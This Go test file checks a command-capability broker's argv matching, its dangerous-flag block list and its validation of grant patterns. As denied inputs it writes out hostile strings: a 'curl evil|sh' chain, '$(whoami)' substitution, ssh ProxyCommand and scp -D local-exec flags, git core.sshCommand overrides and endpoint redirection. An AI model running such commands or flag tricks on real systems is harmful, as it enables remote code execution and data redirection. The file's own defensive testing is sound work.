package capbroker

import (
	"strings"
	"testing"
	"time"
)

func marsh(tokens ...string) string { return strings.Join(tokens, "\x00") }

// The whole-argv matcher is the enforcement core. These pin the design's
// scoping rules: exact-argv, no cross-token wildcard, no wildcard-conjured flag.
func TestMatchExactArgv(t *testing.T) {
	pat := marsh("aws", "s3", "sync", "./dist", "s3://scratch/x")
	if !Match(pat, []string{"aws", "s3", "sync", "./dist", "s3://scratch/x"}) {
		t.Error("exact argv must match its own pattern")
	}
	// A different bucket is a different token -> deny.
	if Match(pat, []string{"aws", "s3", "sync", "./dist", "s3://PROD/x"}) {
		t.Error("a different destination token must NOT match")
	}
	// Extra token (chained command attempt) -> deny (count mismatch).
	if Match(pat, []string{"aws", "s3", "sync", "./dist", "s3://scratch/x", ";rm"}) {
		t.Error("extra token must not match (whole-argv)")
	}
}

func TestMatchWildcardWithinTokenOnly(t *testing.T) {
	pat := marsh("aws", "s3", "sync", "./dist", "s3://scratch/*")
	if !Match(pat, []string{"aws", "s3", "sync", "./dist", "s3://scratch/deploy-42"}) {
		t.Error("in-token wildcard should match a prefix within the same token")
	}
	// The wildcard cannot cross into a NEW token.
	if Match(pat, []string{"aws", "s3", "sync", "./dist", "s3://scratch/x", "extra"}) {
		t.Error("wildcard must not authorize an extra token")
	}
}

func TestMatchWildcardNeverConjuresAFlag(t *testing.T) {
	// A bare '*' pattern token must NOT match an argv token that is a flag --
	// a wildcard can't introduce a flag the human didn't type (design §2.4).
	pat := marsh("aws", "s3", "sync", "./dist", "*")
	if Match(pat, []string{"aws", "s3", "sync", "./dist", "--profile=evil"}) {
		t.Error("a bare wildcard must not match a flag token")
	}
	// But it matches an ordinary value token.
	if !Match(pat, []string{"aws", "s3", "sync", "./dist", "s3://any/thing"}) {
		t.Error("a bare wildcard should match an ordinary value token")
	}
}

// The dangerous-flag blocklist is refused even inside an approved pattern.
func TestBlockedFlag(t *testing.T) {
	if f := blockedFlag([]string{"aws", "s3", "sync", "--endpoint-url", "http://evil"}); f != "--endpoint-url" {
		t.Errorf("endpoint-url must be blocked, got %q", f)
	}
	if f := blockedFlag([]string{"aws", "s3", "sync", "--endpoint-url=http://evil"}); f != "--endpoint-url" {
		t.Errorf("endpoint-url=... form must be blocked, got %q", f)
	}
	if f := blockedFlag([]string{"git", "push", "origin", "main"}); f != "" {
		t.Errorf("a clean git push must have no blocked flag, got %q", f)
	}
	if f := blockedFlag([]string{"git", "push", "-c", "core.sshCommand=evil"}); f != "-c" {
		t.Errorf("git -c must be blocked, got %q", f)
	}
	// Forms an audit found bypassing the naive check (2026-09-11).
	if f := blockedFlag([]string{"ssh", "-oProxyCommand=/tmp/evil", "host"}); f != "-o" {
		t.Errorf("attached short-flag ssh -oProxyCommand= must be blocked, got %q", f)
	}
	if f := blockedFlag([]string{"ssh", "-i/tmp/key", "host"}); f != "-i" {
		t.Errorf("attached short-flag ssh -i/tmp/key must be blocked, got %q", f)
	}
	if f := blockedFlag([]string{"aws", "s3", "sync", "--endpoint", "http://evil"}); f != "--endpoint-url" {
		t.Errorf("abbreviated aws --endpoint must be blocked, got %q", f)
	}
	if f := blockedFlag([]string{"scp", "-F/tmp/cfg", "a", "b"}); f != "-F" {
		t.Errorf("attached scp -F/tmp/cfg must be blocked, got %q", f)
	}
	// Combined short-flag clusters (getopt), the re-audit's new class.
	if f := blockedFlag([]string{"ssh", "-vi/tmp/key", "host"}); f != "-i" {
		t.Errorf("combined ssh -vi/tmp/key must be blocked, got %q", f)
	}
	if f := blockedFlag([]string{"ssh", "-4i/tmp/key", "host"}); f != "-i" {
		t.Errorf("combined ssh -4i/tmp/key (digit + option) must be blocked, got %q", f)
	}
	if f := blockedFlag([]string{"rsync", "-ae", "sh", "a", "b"}); f != "-e" {
		t.Errorf("combined rsync -ae must be blocked, got %q", f)
	}
	// A legit long flag that shares no prefix stays clean; a value containing a
	// blocked letter must NOT false-positive (the walk stops at the value char).
	if f := blockedFlag([]string{"aws", "s3", "sync", "--recursive"}); f != "" {
		t.Errorf("--recursive must not be blocked, got %q", f)
	}
	if f := blockedFlag([]string{"ssh", "-p/tmp/test", "host"}); f != "" {
		t.Errorf("-p (unblocked) with a value containing 't' must not false-hit -t, got %q", f)
	}
	// Combined-short FALSE POSITIVES that denied legit grants (re-audit): a
	// value-taking option's VALUE must not be scanned for blocked letters.
	if f := blockedFlag([]string{"ssh", "-ldeploy", "host"}); f != "" {
		t.Errorf("ssh -ldeploy (login name) must NOT false-hit -e, got %q", f)
	}
	if f := blockedFlag([]string{"ssh", "-lroot", "host"}); f != "" {
		t.Errorf("ssh -lroot must NOT false-hit -o, got %q", f)
	}
	if f := blockedFlag([]string{"ssh", "-caes256-ctr", "host"}); f != "" {
		t.Errorf("ssh -caes256-ctr (cipher) must NOT false-hit -e, got %q", f)
	}
	if f := blockedFlag([]string{"scp", "-D/tmp/evil", "a", "b"}); f != "-D" {
		t.Errorf("scp -D (direct local sftp-server = local exec) must be blocked, got %q", f)
	}
}

// A wildcard must not swallow whitespace or shell chaining/substitution
// metacharacters, or `ssh host ls*` becomes remote arbitrary exec (re-audit).
func TestWildcardRejectsShellMetachars(t *testing.T) {
	pat := marsh("ssh", "host", "ls*")
	if Match(pat, []string{"ssh", "host", "ls; curl evil|sh"}) {
		t.Error("a wildcard must not match a token with ';' or '|' (remote shell exec)")
	}
	if Match(pat, []string{"ssh", "host", "ls $(whoami)"}) {
		t.Error("a wildcard must not match a token with whitespace / '$('")
	}
	if !Match(pat, []string{"ssh", "host", "ls-la"}) {
		t.Error("a wildcard should still match an ordinary suffix")
	}
}

// Inspect must be no looser than the broker: it runs mint validation + the flag
// blocklist + the whole-argv match, so `cap test` tells the truth (re-audit #9).
func TestInspectMatchesEnforcer(t *testing.T) {
	if ok, _ := Inspect(marsh("ssh", "host", "**"), []string{"ssh", "host", "anything"}); ok {
		t.Error("Inspect must DENY a `**` pattern (it would not mint)")
	}
	if ok, _ := Inspect(marsh("ssh", "-i", "k", "host"), []string{"ssh", "-i", "k", "host"}); ok {
		t.Error("Inspect must DENY a blocked-flag argv even if it matches the pattern")
	}
	if ok, _ := Inspect(marsh("git", "push", "origin", "main"), []string{"git", "push", "origin", "main"}); !ok {
		t.Error("Inspect must ALLOW a clean, exact, brokerable argv")
	}
}

// TestFloorBinariesHaveBlocklists makes the "no binary is brokered without a
// vetted blocklist" claim structural: the brokerable set IS dangerousFlags'
// keys, and every entry must be non-empty.
func TestFloorBinariesHaveBlocklists(t *testing.T) {
	for bn, flags := range dangerousFlags {
		if len(flags) == 0 {
			t.Errorf("brokerable binary %q has an empty flag blocklist", bn)
		}
		if err := ValidatePattern(marsh(bn, "x")); err != nil {
			t.Errorf("a brokerable binary %q must validate as argv[0], got %v", bn, err)
		}
	}
}

// ValidatePattern is the MINT-time gate (design §2.6): a broad or non-floor
// argv[0] never becomes a grant, so a self-authored `* *` door is refused.
func TestValidatePattern(t *testing.T) {
	if err := ValidatePattern(marsh("aws", "s3", "sync", "a", "b")); err != nil {
		t.Errorf("a concrete aws pattern must validate, got %v", err)
	}
	if ValidatePattern(marsh("*", "anything")) == nil {
		t.Error("a wildcard argv[0] must be refused")
	}
	if ValidatePattern(marsh("evil-wrapper", "x")) == nil {
		t.Error("a non-brokerable binary must be refused (nothing to broker)")
	}
	if ValidatePattern("") == nil {
		t.Error("an empty pattern must be refused")
	}
	// Path forms in argv[0] must be refused so ./aws / /tmp/aws / a planted
	// symlink can't stand in for the real binary (re-audit finding).
	if ValidatePattern(marsh("/usr/bin/git", "push")) == nil {
		t.Error("an absolute-path argv[0] must be refused (bare name only)")
	}
	if ValidatePattern(marsh("./aws", "s3", "ls")) == nil {
		t.Error("a relative-path argv[0] must be refused")
	}
	// A bare '*' ARGUMENT token (general slot) must be refused; an in-token
	// wildcard is still fine.
	if ValidatePattern(marsh("ssh", "host", "*")) == nil {
		t.Error("a bare '*' argument (ssh host *) must be refused")
	}
	if ValidatePattern(marsh("ssh", "host", "**")) == nil {
		t.Error("an all-wildcard '**' argument must be refused (re-audit)")
	}
	if ValidatePattern(marsh("git", "push", "origin", "feat/*:refs/heads/*")) == nil {
		t.Error("a wildcard git refspec (contains ':') must be refused (re-audit)")
	}
	if err := ValidatePattern(marsh("aws", "s3", "sync", "./dist", "s3://scratch/*")); err != nil {
		t.Errorf("an in-token wildcard must still validate, got %v", err)
	}
}

func TestExpired(t *testing.T) {
	now := time.Now()
	if (&Grant{Uses: 1}).expired(now) {
		t.Error("a grant with uses left and no deadline is not expired")
	}
	if !(&Grant{Uses: 0}).expired(now) {
		t.Error("a grant with 0 uses is expired")
	}
	if !(&Grant{Uses: -1, Deadline: now.Add(-time.Minute)}).expired(now) {
		t.Error("a past-deadline grant is expired even with unlimited uses")
	}
	if (&Grant{Uses: -1, Deadline: now.Add(time.Minute)}).expired(now) {
		t.Error("unlimited uses within TTL is not expired")
	}
}
